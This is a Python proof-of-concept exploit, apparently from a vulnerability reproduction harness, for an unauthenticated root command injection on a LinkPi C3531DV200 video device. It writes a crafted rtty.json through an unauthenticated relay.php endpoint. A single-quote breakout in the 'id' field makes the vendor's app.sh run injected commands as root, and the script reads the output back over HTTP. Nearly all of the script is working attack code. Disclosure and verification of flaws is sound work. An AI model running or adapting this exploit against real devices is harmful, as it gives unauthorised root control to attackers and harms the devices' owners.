#!/usr/bin/env python3
"""VULN-appsh-rtty-config-cmd-injection - LinkPi C3531DV200 20260930 unauthenticated
root command injection through the vendor service supervisor
/link/shell/app.sh (start_monitor -> mk_rtty_monitor -> sh -c).

Chain (all through the nginx front-end on port 80, no authentication):

  1. POST /link/relay.php  {"url":"conf/saveConfigFile",
                            "data":{"path":"config/rtty.json","data":"..."}}
       -> Link\\Ctx\\Conf::saveConfigFile()  file_put_contents("/link/".$path, $data)
       -> attacker writes /link/config/rtty.json  (enable=true, id="...")
     (relay.php is the unauthenticated dispatcher of CVE-2026-155911.)

  2. /link/shell/app.sh  start_monitor()  (started by /link/shell/init.sh line 20
     on every boot; in the lab container it is started with docker exec, see §2)
     loops every 3 s over /tmp/app.monitor.list.  /usr/bin/rtty is in the list and
     is never running while rtty.json has enable=false, so on every iteration:

         app_path=/usr/bin/rtty -> prog=$(mk_rtty_monitor)

     mk_rtty_monitor (app.sh 124-153) reads /link/config/rtty.json and builds

         rttypath="/usr/bin/rtty -I '$id' -h '$ip' -p 5912 -a -v -d '$des'"

     The id/ip/des/token values are pasted into single-quoted shell words
     WITHOUT escaping single quotes.  start_monitor then runs

         sh -c "$prog" &

     so a single quote inside `id` breaks out of the quoting:

         id = x' & id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #

         sh -c "/usr/bin/rtty -I 'x' & id > /link/config/<probe>; cat /proc/net/tcp > ...; #' -h ..."

     -> the injected commands run as root (app.sh is started by init as root).

  3. Readback: GET /config/<probe>  (nginx location /config/ -> alias /link/config/,
     unauthenticated) shows "uid=0(root) gid=0(root) groups=0(root)".

  Timing: the injection fires on the next start_monitor iteration (<= ~3 s).

  Source address: the PoC keeps one HTTP keep-alive connection open to the nginx
  front-end while the injected `cat /proc/net/tcp` runs, so the snapshot that is
  written to /link/config/<src> contains an ESTABLISHED :80 connection whose remote
  peer is the Docker port-forward client (192.168.65.1), i.e. a non-loopback
  source outside the container.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import secrets
import socket
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay_save(base, path, content):
    payload = json.dumps({"url": "conf/saveConfigFile",
                          "data": {"path": path, "data": content}})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def decode_addr(a):
    ip_hex, port_hex = a.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def established_http_peers(proc_tcp_text, local_port=80):
    peers = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_addr(f[1])
            rip, rport = decode_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            peers.append((lip, lport, rip, rport))
    return peers


class HoldConn:
    """Keep one HTTP keep-alive connection to nginx open while the injected
    `cat /proc/net/tcp` runs, so the snapshot contains an ESTABLISHED :80
    connection coming from the non-loopback Docker port-forward client."""

    def __init__(self, host, port):
        self.sock = None
        try:
            s = socket.create_connection((host, port), timeout=5)
            s.sendall(("GET /dashboard.php HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n"
                       % host).encode())
            s.settimeout(3)
            try:
                s.recv(512)
            except Exception:
                pass
            self.sock = s
        except Exception:
            self.sock = None

    def close(self):
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "rtty_%s.txt" % secrets.token_hex(4)
    srcprobe = "rtty_src_%s.txt" % secrets.token_hex(4)
    checks = Checks()
    evidence_parts = []

    # keep one connection open during the whole run (source-address evidence)
    hold = HoldConn(host, port)

    # 1. control: the UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe absent
    st, _, _ = http_request(base + "/config/" + probe)
    checks.add("control: GET /config/%s -> 404 before trigger" % probe, st == 404, "HTTP %s" % st)

    # 3. trigger: unauthenticated config write via relay.php -> /link/config/rtty.json
    idval = "x' & id > /link/config/%s; cat /proc/net/tcp > /link/config/%s; #" % (probe, srcprobe)
    cfg = json.dumps({"enable": True, "ip": "127.0.0.1", "id": idval, "des": "d", "token": ""},
                     ensure_ascii=False)
    st, _, body = relay_save(base, "config/rtty.json", cfg)
    checks.add("trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/rtty.json",
               st == 200 and "OK" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))

    # 4. verify: start_monitor -> mk_rtty_monitor -> sh -c -> injected command as root
    ok, body = False, ""
    deadline = time.time() + 25
    st = 0
    while time.time() < deadline:
        st, _, body = http_request(base + "/config/" + probe)
        if st == 200 and "uid=0(root)" in body:
            ok = True
            break
        time.sleep(0.3)
    checks.add(("verify: GET /config/%s -> uid=0(root) (app.sh mk_rtty_monitor single-quote breakout)"
                % probe), ok, "HTTP %s body=%r" % (st, (body.strip()[:120] if body else "")))
    if ok:
        evidence_parts.append("GET /config/%s -> %r" % (probe, body.strip()[:60]))

    # 5. source-address evidence written by the same injected command
    st, _, body = http_request(base + "/config/" + srcprobe)
    peers = established_http_peers(body) if st == 200 else []
    nonloop = [p for p in peers if p[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer",
               bool(nonloop), "peers=%r" % (peers[:3],))
    if nonloop:
        evidence_parts.append("container-side source %s" % nonloop[0][2])

    hold.close()

    # 6. control: web tier unaffected
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "root command injection via app.sh mk_rtty_monitor")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
